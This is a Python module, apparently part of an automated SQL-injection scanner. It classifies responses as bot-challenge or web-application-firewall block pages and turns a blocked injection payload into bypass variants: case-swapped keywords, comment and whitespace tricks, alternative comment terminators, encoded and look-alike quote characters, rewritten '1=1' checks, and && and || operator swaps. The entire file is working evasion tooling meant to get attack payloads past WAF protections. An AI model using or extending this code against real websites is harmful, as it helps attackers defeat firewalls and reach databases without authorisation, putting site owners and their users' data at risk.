"""WAF / challenge classification and the bypass mutation layer."""
from __future__ import annotations

import re

CHALLENGE_MARKERS = (
    "just a moment",
    "cf_chl_opt",
    "challenge-platform",
    "verify you are human",
    "turnstile",
    "checking your browser",
)

WAF_MARKERS = (
    "attention required",
    "you have been blocked",
    "access denied",
    "request blocked",
    "web application firewall",
    "mod_security",
    "modsecurity",
    "incapsula",
    "sucuri",
    "akamai",
    "ray id",
)


def classify_block(resp) -> str | None:
    """Return "challenge", "waf", or None.

    Only a real WAF block page counts as "waf" — not a challenge page and not
    a plain app-level 403 with no block-page markers.
    """
    if resp.status is None:
        return None
    body = (resp.body or "").lower()
    if any(m in body for m in CHALLENGE_MARKERS):
        return "challenge"
    if resp.status in (403, 406, 429, 503) and any(m in body for m in WAF_MARKERS):
        return "waf"
    return None


_KEYWORD_RE = re.compile(
    r"\b(SELECT|UNION|AND|OR|SLEEP|BENCHMARK|WAITFOR|DELAY|WHERE|FROM|ORDER|"
    r"BY|NULL|CAST|CASE|WHEN|THEN|ELSE|END|LIMIT|OFFSET|HAVING|GROUP)\b",
    re.IGNORECASE,
)


def _swap_case(payload: str) -> str:
    return _KEYWORD_RE.sub(lambda m: m.group(0).swapcase(), payload)


def waf_bypass_variants(payload: str) -> list[str]:
    """Mechanism-based mutations of a blocked payload — tried in order."""
    out: list[str] = []

    # 1. keyword case swap
    out.append(_swap_case(payload))

    # 2. whitespace -> comment split / tab / newline
    if " " in payload:
        out.append(payload.replace(" ", "/**/"))
        out.append(_swap_case(payload).replace(" ", "/**/"))
        out.append(payload.replace(" ", "\t"))
        out.append(payload.replace(" ", "\n"))

    # 3. statement terminator variants
    if "-- -" in payload:
        out.append(payload.replace("-- -", "#"))
        out.append(payload.replace("-- -", "--"))
        out.append(payload.replace("-- -", "--+"))
        out.append(payload.replace("-- -", "#\n"))

    # 4. quote encodings / alternative quote characters (WAF normalizer vs
    #    backend parser mismatch; cf. multibyte-quote SQLi-WAF bypass notes)
    if "'" in payload:
        out.append(payload.replace("'", "%27"))        # double-decode class
        out.append(payload.replace("'", "＇"))     # fullwidth apostrophe
        out.append(payload.replace("'", "’"))     # right single quotation mark
        out.append(payload.replace("'", "ʼ"))     # modifier letter apostrophe
        out.append(payload.replace("'", "\\u0027"))    # JSON unicode escape

    # 5. comparison rewrites (break `1=1` / `1=2` signatures)
    if "1=1" in payload or "1=2" in payload:
        out.append(payload.replace("1=1", "(1)=(1)").replace("1=2", "(1)=(2)"))

    # 6. operator substitution (MySQL: && / || are AND / OR synonyms)
    if re.search(r"(?i)\bAND\b", payload):
        out.append(re.sub(r"(?i)\bAND\b", "&&", payload))
    if re.search(r"(?i)\bOR\b", payload):
        out.append(re.sub(r"(?i)\bOR\b", "||", payload))

    seen: set[str] = set()
    uniq: list[str] = []
    for v in out:
        if v and v != payload and v not in seen:
            seen.add(v)
            uniq.append(v)
    return uniq
